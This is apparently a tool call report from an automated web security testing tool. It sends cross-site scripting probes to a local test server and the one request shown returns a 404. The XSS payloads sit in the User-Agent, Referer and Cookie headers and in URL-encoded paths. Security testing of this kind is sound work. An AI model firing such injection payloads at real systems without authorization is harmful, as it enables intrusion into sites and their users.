# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-6
- **Identifier**: test_header_cookie_path_inject
- **Call ID**: 3EfY0sa7ubkdDbp7ukxMEIBQNIu

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32868
concurrent: 4
delay-seconds: 0
headers: |-
    User-Agent: <script>alert('XSS')</script>
    Referer: <script>alert('XSS')</script>
    Cookie: name=<script>alert('XSS')</script>
https: auto
keyword: XSS
max-body-size: 2048
method: GET
paths: \n/page\n/page/%3Cscript%3Ealert('XSS')%3C/script%3E\n/%3Cscript%3Ealert('XSS')%3C/script%3E\n/static/%3Cscript%3Ealert('XSS')%3C/script%3E\n
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 1
[info] Concurrency: 4, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/1] \n/page\n/page/%3Cscript%3Ealert('XSS')%3C/script%3E\n/%3Cscript%3Ealert('XSS')%3C/script%3E\n/static/%3Cscript%3Ealert('XSS')%3C/script%3E\n -> Status: 404, Size: 232 bytes
[info] === Batch Request Summary ===
[info] Total: 1, Success: 1, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1274103398.txt
[info] === Batch HTTP Request Results ===
Total Requests: 1
Successful: 1
Filtered: 0
Errors: 0

--- Request #1 ---
Path: \n/page\n/page/%3Cscript%3Ealert('XSS')%3C/script%3E\n/%3Cscript%3Ealert('XSS')%3C/script%3E\n/static/%3Cscript%3Ealert('XSS')%3C/script%3E\n
Status: 404
Size: 232 bytes
HTTPS: false
Response:
HTTP/1.0 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 04 Jun 2026 11:01:10 GMT
Content-Length: 232

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      \n/page\n/page/%3Cscript%3Ealert('XSS')%3C/sc...   404      232       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
